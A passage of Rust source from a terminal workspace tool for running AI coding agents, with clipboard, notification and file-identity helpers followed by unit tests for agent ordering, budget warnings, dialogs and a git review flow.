            added += crate::review::untracked_added(&full);
        }
    }
    Some((files, added, removed))
}

fn parse_shortstat(s: &str) -> (u32, u32, u32) {
    let mut r = (0, 0, 0);
    for part in s.split(',') {
        let part = part.trim();
        let n: u32 = part.split_whitespace().next().and_then(|n| n.parse().ok()).unwrap_or(0);
        if part.contains("file") {
            r.0 = n;
        } else if part.contains("insertion") {
            r.1 = n;
        } else if part.contains("deletion") {
            r.2 = n;
        }
    }
    r
}

/// A burst of completions gets one sound, without delaying the workspace.
fn completion_sound_due(last: Option<Instant>, now: Instant) -> bool {
    last.is_none_or(|last| now.duration_since(last) >= Duration::from_secs(2))
}

/// Play a sound once, in the background.
fn play_sound(tone: &crate::config::Tone) {
    use crate::config::Tone;
    match tone {
        Tone::Off => {}
        Tone::Builtin(b) => crate::platform::play(b.name(), b.wav()),
        Tone::File(p) => crate::platform::play_file(p),
    }
}

/// What a notification waiting for a click is about: an agent, or the
/// workspace's or the month's budget. Each has at most one waiting.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum About {
    Agent(u32),
    Budget,
    MonthlyBudget,
}

impl About {
    /// The agent a click on it opens.
    fn agent(self) -> Option<u32> {
        match self {
            About::Agent(id) => Some(id),
            _ => None,
        }
    }
}

/// The most notifications kept waiting for a click: each holds a
/// `notify-send` and a thread until it's clicked, closed or withdrawn, and a
/// notification server may keep urgent ones up for good.
const MAX_NOTICES: usize = 16;

fn desktop_notify(title: &str, body: &str, urgent: bool, clicked: Option<Box<dyn FnOnce() + Send>>) -> Option<crate::platform::Notice> {
    if std::env::var_os("TRIX_NO_NOTIFY").is_some() {
        return None;
    }
    crate::platform::notify(title, body, urgent, clicked)
}

/// trix's own copies (selection, paths): the user asked for them.
pub fn copy_to_clipboard(out: &Out, text: &str) {
    // OSC 52 reaches the attached terminal (works over SSH too)…
    send_osc52(out, text);
    // …and the system clipboard covers terminals that ignore it.
    crate::platform::copy(text);
}

fn send_osc52(out: &Out, text: &str) {
    let b64 = base64(text.as_bytes());
    out.send(format!("\x1b]52;c;{b64}\x07").as_bytes());
}

fn base64(data: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(data.len().div_ceil(3) * 4);
    for chunk in data.chunks(3) {
        let b = [chunk[0], *chunk.get(1).unwrap_or(&0), *chunk.get(2).unwrap_or(&0)];
        let n = (b[0] as u32) << 16 | (b[1] as u32) << 8 | b[2] as u32;
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 { T[(n >> 6) as usize & 63] as char } else { '=' });
        out.push(if chunk.len() > 2 { T[n as usize & 63] as char } else { '=' });
    }
    out
}

/// What tells one file at a path from another put there since: its device,
/// inode, size and modification time.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub struct FileId(u64, u64, u64, Option<std::time::SystemTime>);

impl FileId {
    pub fn of(path: &Path) -> Option<FileId> {
        use std::os::unix::fs::MetadataExt;
        let m = std::fs::metadata(path).ok()?;
        Some(FileId(m.dev(), m.ino(), m.len(), m.modified().ok()))
    }
}

impl App {
    /// The trix binary this server runs, and whether the file at its path has
    /// been replaced or removed since the server started.
    pub fn binary(&self) -> (&Path, bool) {
        let (path, started) = &self.binary;
        (path, FileId::of(path) != *started)
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn file_id_tells_a_replaced_or_removed_binary() {
        let path = std::env::temp_dir().join(format!("trix-file-id-{}", std::process::id()));
        std::fs::write(&path, b"trix 1.8.0").unwrap();
        let started = FileId::of(&path);
        assert!(started.is_some());
        assert_eq!(FileId::of(&path), started, "untouched");
        // An upgrade writes a new file and renames it over the old: a new inode.
        let next = path.with_extension("new");
        std::fs::write(&next, b"trix 1.9.0").unwrap();
        std::fs::rename(&next, &path).unwrap();
        assert_ne!(FileId::of(&path), started, "replaced");
        std::fs::remove_file(&path).unwrap();
        assert_eq!(FileId::of(&path), None, "removed");
    }

    use super::*;

    #[test]
    fn agents_whose_holders_outlived_the_server_come_back() {
        let dir = std::env::temp_dir().join(format!("trix-test-reattach-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("h.sock");
        let mut spec = crate::holder::tests::spec("/bin/sh", &["-c", "echo before; while read l; do echo \"after $l\"; done"]);
        spec.session = crate::session::name().into();
        spec.id = 7;
        let meta = crate::agent::Meta {
            kind: "shell".into(),
            name: "counter".into(),
            cwd: std::env::temp_dir(),
            pos: 0,
            focused: true,
            pinned: true,
            family: Some("count".into()),
            ..Default::default()
        };
        spec.meta = serde_json::to_string(&meta).unwrap();
        let held = crate::holder::Held::start(&spec, &path).unwrap();
        let pid = held.pid;
        let serving = std::thread::spawn(move || held.serve());
        // Its first output is in the holder's buffer before any server comes.
        let deadline = Instant::now() + Duration::from_secs(5);
        while !String::from_utf8_lossy(&crate::holder::attach(&path).unwrap().replay).contains("before") && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }

        let mut app = test_app();
        let saved = |name: &str| SavedAgent { kind: "shell".into(), name: name.into(), cwd: "/tmp".into(), command: None, session: None, pinned: false, inherited: Vec::new(), family: None };
        app.pending_restore = Some(Saved::new(1, vec![saved("counter"), saved("other")]));
        // And one whose holder can't be reached now: its id stays taken.
        assert_eq!(app.reattach_from(vec![(7, path.clone()), (12, dir.join("unreachable.sock"))]), 1);
        let a = &app.agents[0];
        assert_eq!((a.id, a.name.as_str(), a.kind, a.pid, a.pinned, a.state), (7, "counter", Kind::Shell, pid, true, State::Idle));
        assert_eq!(a.family.as_deref(), Some("count"), "a clone's family comes back from its holder");
        assert!(a.screen_text().contains("before"), "the screen comes back from the replay: {:?}", a.screen_text());
        assert_eq!(app.next_id, 13, "new agents can't take their ids (their hooks report them)");
        let offer: Vec<&str> = app.pending_restore.as_ref().unwrap().agents.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(offer, ["other"], "what came back isn't offered again");

        // Typing reaches the program through the holder, and its answer the screen.
        app.agents[0].write(&b"x\r"[..]);
        let deadline = Instant::now() + Duration::from_secs(5);
        while !app.agents[0].screen_text().contains("after x") && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(app.agents[0].screen_text().contains("after x"));

        // Closing it is the end of it: holder and program.
        app.close(7);
        serving.join().unwrap();
        // Stopped by then, but reaped a moment later (the holder's own thread).
        crate::holder::wait_gone(&[pid], Duration::from_secs(2));
        assert!(!crate::platform::alive(pid));
        assert!(!path.exists());
        let _ = std::fs::remove_dir_all(dir);
    }

    fn test_app() -> App {
        let (tx, _rx) = std::sync::mpsc::channel();
        // A worktree setup really launches this. macOS has no /bin/true.
        let mut app = App::new(tx, "/nonexistent.sock".into(), Default::default(), "/usr/bin/true".into(), crate::session::Out::default());
        app.pending_restore = None;
        app
    }

    fn spend_of(model: &str, input: u64, output: u64) -> crate::usage::Spend {
        crate::usage::Spend::from([(crate::usage::Bucket { model: model.into(), fast: false, prompt: 0 }, crate::usage::Tokens { input, output, ..Default::default() })])
    }

    #[test]
    fn the_monthly_budget_warns_once_then_says_when_over() {
        let mut app = test_app();
        app.config.cost.monthly_budget = Some(300.0);
        let toast = |app: &App| app.toast.as_ref().map(|t| (t.text.clone(), t.kind == ToastKind::Bad));
        let now = crate::ledger::Ym::now();
        let month = |input: u64| crate::ledger::Month { days: [(1, spend_of("claude-opus-5-5", input, 0))].into() };
        // Opus 5.5 at $4 per million in: $200, then $256, then $320.
        app.handle(AppEvent::Month(now, month(50_000_000)));
        assert_eq!(toast(&app), None);
        app.handle(AppEvent::Month(now, month(64_000_000)));
        assert_eq!(toast(&app), Some(("$256 spent this month, 80% of the $300 monthly budget".into(), false)));
        app.toast = None;
        app.handle(AppEvent::Month(now, month(65_000_000)));
        assert_eq!(toast(&app), None, "warned once");
        app.handle(AppEvent::Month(now, month(80_000_000)));
        assert_eq!(toast(&app), Some(("over the monthly budget: $320 spent this month, the budget is $300".into(), true)));
        // A new month starts over.
        app.handle(AppEvent::Month(now.next(), month(64_000_000)));
        assert_eq!(app.month_level, 1, "warned again in the new month");
    }

    /// Claude agents a, b, c… with ids 1, 2, 3…, all at work, none focused
    /// in particular (the first is).
    fn working_agents(names: &[&str]) -> App {
        let mut app = test_app();
        for (n, name) in names.iter().enumerate() {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = n as u32 + 1;
            a.number = n + 1;
            a.name = (*name).into();
            // What the workspace saves it by.
            app.specs.insert(a.id, sleeper(name, Path::new("/tmp")));
            app.agents.push(a);
        }
        for id in 1..=names.len() as u32 {
            hook(&mut app, id, "UserPromptSubmit");
        }
        app
    }

    fn hook(app: &mut App, agent: u32, event: &str) {
        let msg = crate::hooks::HookMsg { agent, source: "claude".into(), event: event.into(), tool: Some("Bash".into()), detail: None, session: None, transcript: None, seq: 0 };
        app.handle(AppEvent::Hook(msg));
    }

    fn hook_named(app: &mut App, name: &str, event: &str) {
        let id = id_of(app, name);
        hook(app, id, event);
    }

    fn order(app: &App) -> Vec<&str> {
        app.agents.iter().map(|a| a.name.as_str()).collect()
    }

    fn id_of(app: &App, name: &str) -> u32 {
        app.agents.iter().find(|a| a.name == name).unwrap().id
    }

    #[test]
    fn an_agent_that_needs_you_goes_to_the_top() {
        let mut app = working_agents(&["a", "b", "c", "d"]);
        hook_named(&mut app, "c", "PermissionRequest");
        assert_eq!(app.agents[0].state, State::Blocked);
        assert_eq!(order(&app), ["c", "a", "b", "d"]);
        // Two in turn: the newest first.
        hook_named(&mut app, "d", "PermissionRequest");
        assert_eq!(order(&app), ["d", "c", "a", "b"]);
        // Answered, it stays where it went; still blocked, it doesn't move again.
        hook_named(&mut app, "d", "UserPromptSubmit");
        hook_named(&mut app, "c", "PermissionRequest");
        assert_eq!(order(&app), ["d", "c", "a", "b"]);
        // Already first: nothing changes.
        hook_named(&mut app, "d", "PermissionRequest");
        assert_eq!(order(&app), ["d", "c", "a", "b"]);
        // Saved in that order, so a restore brings it back so.
        let saved: Vec<String> = app.snapshot().agents.iter().map(|s| s.name.clone()).collect();
        assert_eq!(saved, ["d", "c", "a", "b"]);
    }

    #[test]
    fn an_agent_that_needs_you_goes_below_the_pinned_ones() {
        let mut app = working_agents(&["a", "b", "c", "d"]);
        app.toggle_pin(id_of(&app, "b"));
        app.toggle_pin(id_of(&app, "d"));
        assert_eq!(order(&app), ["b", "d", "a", "c"]);
        hook_named(&mut app, "c", "PermissionRequest");
        assert_eq!(order(&app), ["b", "d", "c", "a"], "first after the pinned");
        // A pinned one that needs you stays where it is.
        hook_named(&mut app, "d", "PermissionRequest");
        assert_eq!(order(&app), ["b", "d", "c", "a"]);
        // Already in the first unpinned place: nothing changes.
        hook_named(&mut app, "c", "UserPromptSubmit");
        hook_named(&mut app, "c", "PermissionRequest");
        assert_eq!(order(&app), ["b", "d", "c", "a"]);
    }

    #[test]
    fn only_needing_you_moves_an_agent() {
        let mut app = working_agents(&["a", "b", "c"]);
        hook_named(&mut app, "c", "Stop");
        assert_eq!(app.agents[2].state, State::Done);
        assert!(app.agents[2].unseen);
        assert_eq!(order(&app), ["a", "b", "c"], "finished: no move");
    }

    #[test]
    fn alt_number_stays_bound_to_its_agent_across_reorders() {
        let mut app = working_agents(&["claude", "gemini", "codex", "shell"]);
        let jump = |app: &mut App, c: char| app.on_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::ALT));
        // codex (#3) needs you and moves to the top, just before alt+3 lands.
        hook_named(&mut app, "codex", "PermissionRequest");
        assert_eq!(order(&app), ["codex", "claude", "gemini", "shell"]);
        assert_eq!(app.agent_number(0), 3);
        jump(&mut app, '3');
        assert_eq!(app.agents[app.focus].name, "codex", "alt+3 still opens codex");
        jump(&mut app, '1');
        assert_eq!(app.agents[app.focus].name, "claude");
        jump(&mut app, '2');
        assert_eq!(app.agents[app.focus].name, "gemini");
        jump(&mut app, '4');
        assert_eq!(app.agents[app.focus].name, "shell");
        // Pinning moves shell (#4) to the top; numbers stay bound.
        app.toggle_pin(id_of(&app, "shell"));
        assert_eq!(order(&app), ["shell", "codex", "claude", "gemini"]);
        jump(&mut app, '3');
        assert_eq!(app.agents[app.focus].name, "codex");
        jump(&mut app, '4');
        assert_eq!(app.agents[app.focus].name, "shell");
        // Closing gemini (#2) leaves the others' numbers intact and frees 2 for reuse.
        app.close(id_of(&app, "gemini"));
        assert_eq!(app.next_number(), 2);
        jump(&mut app, '2');
        assert_eq!(app.agents[app.focus].name, "shell", "freed number does not jump elsewhere");
        jump(&mut app, '3');
        assert_eq!(app.agents[app.focus].name, "codex");
    }

    #[test]
    fn the_focus_stays_on_the_agent_you_are_in() {
        let mut app = working_agents(&["a", "b", "c", "d"]);
        app.set_focus(1);
        let b = id_of(&app, "b");
        app.drag = Some(Drag { agent: b, origin: Rect::default(), moved: false });
        // d moves past b: b is one further down, and still the one typed into.
        hook_named(&mut app, "d", "PermissionRequest");
        assert_eq!(order(&app), ["d", "a", "b", "c"]);
        assert_eq!(app.agents[app.focus].id, b);
        assert_eq!(app.drag.as_ref().map(|d| d.agent), Some(b));
        // The focused agent itself moving: the focus goes with it.
        hook(&mut app, b, "PermissionRequest");
        assert_eq!(order(&app), ["b", "d", "a", "c"]);
        assert_eq!(app.agents[app.focus].id, b);
        // An agent behind the focus moving to a place behind it too.
        app.toggle_pin(id_of(&app, "a"));
        app.set_focus(app.index_of(id_of(&app, "a")).unwrap());
        hook_named(&mut app, "c", "PermissionRequest");
        assert_eq!(order(&app), ["a", "c", "b", "d"]);
        assert_eq!(app.agents[app.focus].name, "a");
    }

    #[test]
    fn budgets_warn_once_then_say_when_over() {
        let mut app = test_app();
        app.config.cost.budget = Some(10.0);
        app.config.cost.agent_budget = Some(6.0);
        for (id, name) in [(1, "web"), (2, "api")] {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.name = name.into();
            app.agents.push(a);
        }
        let (web, api) = (app.agents[0].id, app.agents[1].id);
        let toast = |app: &App| app.toast.as_ref().map(|t| (t.text.clone(), t.kind == ToastKind::Bad));
        // Opus 5.5 at $4 per million in.
        app.handle(AppEvent::Spend(web, spend_of("claude-opus-5-5", 1_000_000, 0)));
        assert_eq!(toast(&app), None, "$4 of 10: nothing to say");
        app.handle(AppEvent::Spend(api, spend_of("claude-opus-5-5", 1_000_000, 0)));
        assert_eq!(toast(&app), Some(("$8.00 spent, 80% of the $10.00 budget".into(), false)));
        app.toast = None;
        app.handle(AppEvent::Spend(api, spend_of("claude-opus-5-5", 1_100_000, 0)));
        assert_eq!(toast(&app), None, "warned once");
        app.handle(AppEvent::Spend(web, spend_of("claude-opus-5-5", 1_600_000, 0)));
        let (text, bad) = toast(&app).unwrap();
        assert!(bad && text.contains("web is over its budget: $6.40 of $6.00"), "{text}");
        assert_eq!(app.budget_levels(), (2, vec![2, 0]), "api: $4.40 of 6, under 80%");
        // A budget raised: under again, and told again next time.
        app.apply_config(crate::config::parse("[cost]\nbudget = 100\n", Path::new("/")));
        assert_eq!(app.budget_levels(), (0, vec![0, 0]));
        assert_eq!(app.budget_level, 0);
        assert_eq!(toast(&app), Some(("config reloaded".into(), false)));
    }

    #[test]
    fn a_reload_that_puts_spend_over_budget_says_so() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.name = "web".into();
        app.agents.push(a);
        let id = app.agents[0].id;
        app.handle(AppEvent::Spend(id, spend_of("claude-opus-5-5", 1_000_000, 0)));
        app.apply_config(crate::config::parse("[cost]\nbudget = 2\n", Path::new("/")));
        let t = app.toast.as_ref().unwrap();
        assert_eq!(t.text, "config reloaded · over budget: $4.00 spent, the budget is $2.00", "not covered by the reload's toast");
        assert!(t.kind == ToastKind::Bad);
        // Near it and over the agent's own at once: being over is what shows.
        app.apply_config(crate::config::parse("[cost]\nbudget = 4.5\nagent_budget = 3\n", Path::new("/")));
        assert_eq!(app.toast.as_ref().unwrap().text, "config reloaded · web is over its budget: $4.00 of $3.00");
    }

    #[test]
    fn closed_agents_still_count_in_the_totals() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.name = "web".into();
        app.agents.push(a);
        let id = app.agents[0].id;
        assert!(!app.listing().lines().next().unwrap().contains('$'), "nothing spent yet");
        app.handle(AppEvent::Spend(id, spend_of("claude-sonnet-5-5", 500_000, 100_000)));
        assert!(app.listing().lines().next().unwrap().ends_with(" · $2.00 · 600k tokens"), "{}", app.listing());
        app.close(id);
        assert!(app.agents.is_empty());
        assert_eq!(crate::usage::total(&app.totals()).total(), 600_000);
        assert!((app.cost_of(&app.totals()).usd - 2.0).abs() < 1e-9);
    }

    #[test]
    fn alt_m_cycles_from_the_sidebar_on_screen() {
        let mut app = test_app();
        let draw = |app: &mut App, w: u16| {
            let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(w, 24)).unwrap();
            term.draw(|f| crate::ui::draw(f, app)).unwrap();
            app.sidebar_drawn
        };
        // Wide chosen, 80 columns: drawn narrow. Every press changes what
        // shows: icons, then narrow again (wide chosen back, still drawn
        // narrow), never a press that does nothing.
        assert_eq!(draw(&mut app, 80), Some(SidebarSize::Narrow));
        app.run(Action::MiniSidebar, 1);
        assert_eq!((app.sidebar_size(), draw(&mut app, 80)), (SidebarSize::Icons, Some(SidebarSize::Icons)));
        app.run(Action::MiniSidebar, 1);
        assert_eq!((app.sidebar_size(), draw(&mut app, 80)), (SidebarSize::Wide, Some(SidebarSize::Narrow)));
        // Wide enough, the plain cycle.
        assert_eq!(draw(&mut app, 140), Some(SidebarSize::Wide));
        app.run(Action::MiniSidebar, 1);
        assert_eq!(draw(&mut app, 140), Some(SidebarSize::Narrow));
        // At 70 every choice draws the icons rail: say so, change nothing.
        app.run(Action::MiniSidebar, 1);
        assert_eq!(draw(&mut app, 140), Some(SidebarSize::Icons));
        app.run(Action::MiniSidebar, 1);
        assert_eq!((app.sidebar_size(), draw(&mut app, 70)), (SidebarSize::Wide, Some(SidebarSize::Icons)));
        app.run(Action::MiniSidebar, 1);
        assert_eq!(app.sidebar_size(), SidebarSize::Wide, "the choice stays");
        assert!(app.toast.is_some(), "and a toast says why nothing changed");
        // Hidden by a narrow window: back as the rail, the one that fits.
        assert_eq!(draw(&mut app, 60), None);
        app.run(Action::MiniSidebar, 1);
        assert_eq!(draw(&mut app, 60), Some(SidebarSize::Icons));
    }

    #[test]
    fn a_dialog_too_short_to_show_its_keys_does_nothing_with_them() {
        let mut app = test_app();
        let key = |app: &mut App, code| app.modal_key(KeyEvent::new(code, KeyModifiers::NONE));
        // The draw found no room for the keys or the input.
        app.dialog_hidden.set(true);
        app.modal = Some(Modal::ConfirmQuit(0));
        key(&mut app, KeyCode::Char('y'));
        key(&mut app, KeyCode::Enter);
        assert!(!app.quit, "quit on a key the dialog didn't show");
        app.modal = Some(Modal::Restore(0));
        key(&mut app, KeyCode::Char('n'));
        assert!(matches!(app.modal, Some(Modal::Restore(_))), "answered a prompt it couldn't show");
        app.modal = Some(Modal::Broadcast(TextInput::new("ship it"), BroadcastTarget::All));
        key(&mut app, KeyCode::Enter);
        assert!(matches!(&app.modal, Some(Modal::Broadcast(i, _)) if i.text == "ship it"), "sent a message it couldn't show");
        assert!(app.toast.take().is_some_and(|t| t.text.contains("too short")), "and says why");
        app.modal = None;
        app.open_new();
        key(&mut app, KeyCode::Enter);
        assert!(app.agents.is_empty() && matches!(app.modal, Some(Modal::New(_))), "launched what it couldn't show");
        assert!(draw_at(&mut app, 60, 7).contains("Resize to see destination"));
        // Esc still closes it.
        key(&mut app, KeyCode::Esc);
        assert!(app.modal.is_none());
        // Shown, y quits.
        app.dialog_hidden.set(false);
        app.modal = Some(Modal::ConfirmQuit(0));
        key(&mut app, KeyCode::Char('y'));
        assert!(app.quit);
    }

    #[test]
    fn a_broadcast_nobody_would_get_stays_open() {
        let mut app = test_app();
        // No agents: nothing is sent, and the message is still there to keep.
        app.modal = Some(Modal::Broadcast(TextInput::new("ship it"), BroadcastTarget::All));
        app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(matches!(&app.modal, Some(Modal::Broadcast(i, _)) if i.text == "ship it"), "the message was lost");
        let t = app.toast.take().map(|t| t.text).unwrap_or_default();
        assert!(t.contains("nothing was sent") && !t.contains("sent to 0"), "{t}");
    }

    #[test]
    fn config_reloads_say_what_happened() {
        let mut app = test_app();
        let read = |text: &str| crate::config::parse(text, std::path::Path::new("/"));
        let toast = |app: &mut App| app.toast.take().map(|t| t.text);
        app.apply_config(read("[keys]\nnew = \"alt+t\"\n"));
        assert_eq!(toast(&mut app).as_deref(), Some("config reloaded"));
        app.apply_config(read("[keys]\nnew = \"t\"\n"));
        let t = toast(&mut app).unwrap_or_default();
        assert!(t.contains("alone would catch") && t.ends_with("kept the previous settings"), "{t}");
        assert_eq!(app.key(crate::config::Action::New), "alt+t");
        // Fixed, back to the settings in use: say so all the same.
        app.apply_config(read("[keys]\nnew = \"alt+t\"\n"));
        assert_eq!(toast(&mut app).as_deref(), Some("config OK again"));
        // Saved again, unchanged: nothing to say.
        app.apply_config(read("[keys]\nnew = \"alt+t\"\n"));
        assert_eq!(toast(&mut app), None);
    }

    /// Two agents, `a` (id 1, focused) and `b` (id 2), with sidebar cards
    /// and pane titles where a frame would have put them.
    fn menu_app() -> App {
        let mut app = test_app();
        for (id, name) in [(1, "a"), (2, "b")] {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.name = name.into();
            a.set_state(State::Idle, false);
            app.agents.push(a);
        }
        app.hits.cards = vec![(Rect::new(0, 2, 20, 3), 1), (Rect::new(0, 5, 20, 3), 2)];
        app.hits.titles = vec![(Rect::new(22, 1, 60, 1), 1)];
        app
    }
    fn click(app: &mut App, button: MouseButton, x: u16, y: u16) {
        app.on_mouse(MouseEvent { kind: MouseEventKind::Down(button), column: x, row: y, modifiers: KeyModifiers::NONE });
    }
    fn hit(app: &mut App, code: KeyCode, m: KeyModifiers) {
        app.on_key(KeyEvent::new(code, m));
    }
    fn menu_of(app: &App) -> Option<Menu> {
        match app.modal {
            Some(Modal::Menu(m)) => Some(m),
            _ => None,
        }
    }

    /// `menu_app`'s agents, with a review open on a worktree whose
    /// `a.txt` changed; and the channel its git steps report on.
    fn review_app(tag: &str) -> (App, std::sync::mpsc::Receiver<AppEvent>, crate::review::tests::Repo, PathBuf) {
        let (keep, _main, wt) = crate::review::tests::repo(tag);
        std::fs::write(wt.join("a.txt"), "one\nTWO\n").unwrap();
        let (tx, rx) = std::sync::mpsc::channel();
        let mut app = App::new(tx, "/nonexistent.sock".into(), Default::default(), "/bin/true".into(), crate::session::Out::default());
        app.pending_restore = None;
        app.agents = std::mem::take(&mut menu_app().agents);
        let r = crate::review::Review::open(1, &wt).unwrap();
        app.modal = Some(Modal::Review(Box::new(r)));
        (app, rx, keep, wt)
    }

    fn review_of(app: &App) -> &crate::review::Review {
        match &app.modal {
            Some(Modal::Review(r)) => r,
            _ => panic!("no review open"),
        }
    }

    /// Run the app's events up to the report of the review's git step. Other
    /// threads share the channel: closing an agent wakes the git poller, whose
    /// `AppEvent::Git` can land first.
    fn handle_until_review(app: &mut App, rx: &std::sync::mpsc::Receiver<AppEvent>) {
        let deadline = Instant::now() + Duration::from_secs(10);
        loop {
            let ev = rx.recv_timeout(deadline.saturating_duration_since(Instant::now())).expect("the git step reports back");
            let done = matches!(ev, AppEvent::Review(..));
            app.handle(ev);
            if done {
                return;
            }
        }
    }

    fn typed(app: &mut App, text: &str) {
        for c in text.chars() {
            hit(app, KeyCode::Char(c), KeyModifiers::NONE);
        }
    }

    fn draw_at(app: &mut App, w: u16, h: u16) -> String {
        let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(w, h)).unwrap();
        term.draw(|f| crate::ui::draw(f, app)).unwrap();
        term.backend().buffer().content().iter().map(|cell| cell.symbol()).collect()
    }

    #[test]
    fn review_cannot_commit_while_hidden_and_keeps_a_visible_draft() {
        use crate::review::Mode;
        let (mut app, _rx, _keep, _wt) = review_app("hidden-review");
        assert!(draw_at(&mut app, 80, 8).contains("Resize to at least"));
        typed(&mut app, "Chidden subject");
        tap(&mut app, KeyCode::Enter);
        assert!(matches!(review_of(&app).mode, Mode::Browse));
        assert!(review_of(&app).busy.is_none());

        draw_at(&mut app, 80, 24);
        typed(&mut app, "Cvisible");
        assert!(draw_at(&mut app, 40, 12).contains("commit message › visible"));
        app.handle(AppEvent::Resize);
        tap(&mut app, KeyCode::Enter); // Before the first short frame.
        for (w, h) in [(80, 8), (80, 11), (18, 24)] {
            draw_at(&mut app, w, h);
            app.handle(AppEvent::Paste("hidden".into()));
            tap(&mut app, KeyCode::Enter);
            assert!(review_of(&app).busy.is_none());
            assert!(matches!(&review_of(&app).mode, Mode::Commit(t) if t.text == "visible"));
        }
        assert!(draw_at(&mut app, 80, 24).contains("commit message › visible"));
        draw_at(&mut app, 80, 8);
        tap(&mut app, KeyCode::Esc);
        tap(&mut app, KeyCode::Esc);
        assert!(app.modal.is_none());
    }

    #[test]
    fn review_wheel_moves_only_while_browsing_and_pastes_edit_at_the_cursor() {
        let (mut app, _rx, _keep, _wt) = review_app("wheel-and-paste");
        let wheel = |app: &mut App, kind| app.handle(AppEvent::Mouse(MouseEvent {
            kind, column: 52, row: 10, modifiers: KeyModifiers::NONE,
        }));
        draw_at(&mut app, 100, 28);
        wheel(&mut app, MouseEventKind::ScrollDown);
        assert_eq!(review_of(&app).cursor, 3);
        tap(&mut app, KeyCode::Enter);
        typed(&mut app, "existing line note");
        wheel(&mut app, MouseEventKind::ScrollUp);
        tap(&mut app, KeyCode::Enter);
        tap(&mut app, KeyCode::Home);
        tap(&mut app, KeyCode::Enter);
        typed(&mut app, "file!");
        tap(&mut app, KeyCode::Left);
        app.handle(AppEvent::Paste(" café\r\nnote".into()));
        wheel(&mut app, MouseEventKind::ScrollDown);
        tap(&mut app, KeyCode::Enter);
        let r = review_of(&app);
        assert_eq!(r.note_at(0).unwrap().body, "file café note!");
        assert_eq!(r.note_at(3).unwrap().body, "existing line note");
        typed(&mut app, "Cfix-!");
        tap(&mut app, KeyCode::Left);
        app.handle(AppEvent::Paste("commit\nsubject".into()));
        assert!(draw_at(&mut app, 100, 28).contains("commit message › fix-commit subject!"));
    }

    #[test]
    fn a_note_left_in_the_review_goes_to_the_agent_as_a_prompt() {
        let (mut app, _rx, _keep, _wt) = review_app("app-notes");
        // To the added line, and a note on it.
        let add = review_of(&app).lines.iter().position(|l| l.kind == crate::review::Kind::Add).unwrap();
        for _ in 0..add {
            hit(&mut app, KeyCode::Char('j'), KeyModifiers::NONE);
        }
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        typed(&mut app, "keep it lower case");
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        assert_eq!(review_of(&app).note_at(add).map(|n| n.body.as_str()), Some("keep it lower case"));
        // Esc while writing drops what's typed, and leaves the review open.
        hit(&mut app, KeyCode::Char('k'), KeyModifiers::NONE);
        hit(&mut app, KeyCode::Char('c'), KeyModifiers::NONE);
        typed(&mut app, "never mind");
        hit(&mut app, KeyCode::Esc, KeyModifiers::NONE);
        assert_eq!(review_of(&app).notes.len(), 1);
        // An agent waiting on a prompt isn't typed into: the notes stay.
        app.agents[0].set_state(State::Blocked, false);
        hit(&mut app, KeyCode::Char('s'), KeyModifiers::NONE);
        let status = review_of(&app).status.clone().unwrap();
        assert!(!status.1 && status.0.starts_with("not sent, notes kept") && status.0.contains("needs you"), "{status:?}");
        assert_eq!(review_of(&app).notes.len(), 1);
        // Free again, it gets them, and the review closes.
        app.agents[0].set_state(State::Idle, false);
        hit(&mut app, KeyCode::Char('s'), KeyModifiers::NONE);
        assert!(app.modal.is_none());
        assert!(app.agents[0].prompted.is_some());
        assert_eq!(app.toast.as_ref().map(|t| t.text.as_str()), Some("sent 1 review note to a"));
    }

    #[test]
    fn the_review_commits_and_refuses_what_cannot_work() {
        let (mut app, rx, _keep, wt) = review_app("app-commit");
        // Merging with changes uncommitted says why instead of asking.
        hit(&mut app, KeyCode::Char('M'), KeyModifiers::SHIFT);
        assert!(review_of(&app).status.as_ref().unwrap().0.contains("uncommitted"));
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Browse));
        // Commit: a message, then enter; no message, no commit.
        hit(&mut app, KeyCode::Char('C'), KeyModifiers::SHIFT);
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Commit(_)));
        typed(&mut app, "Shout two");
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        assert_eq!(review_of(&app).busy, Some(crate::review::Op::Commit("Shout two".into())));
        handle_until_review(&mut app, &rx);
        let r = review_of(&app);
        assert!(r.busy.is_none());
        assert!(r.status.as_ref().is_some_and(|(s, ok)| *ok && s.ends_with("Shout two")), "{:?}", r.status);
        assert!(r.files.is_empty(), "the diff was read again");
        assert_eq!(r.place.ahead, Some(1));
        // Merging asks first: here or on GitHub; esc keeps everything.
        hit(&mut app, KeyCode::Char('M'), KeyModifiers::SHIFT);
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Confirm(crate::review::Op::Merge, 0)));
        hit(&mut app, KeyCode::Esc, KeyModifiers::NONE);
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Browse));
        assert!(review_of(&app).busy.is_none());
        // Cleaning up won't pull a working agent's folder from under it.
        app.agents[0].set_state(State::Working, false);
        hit(&mut app, KeyCode::Char('X'), KeyModifiers::SHIFT);
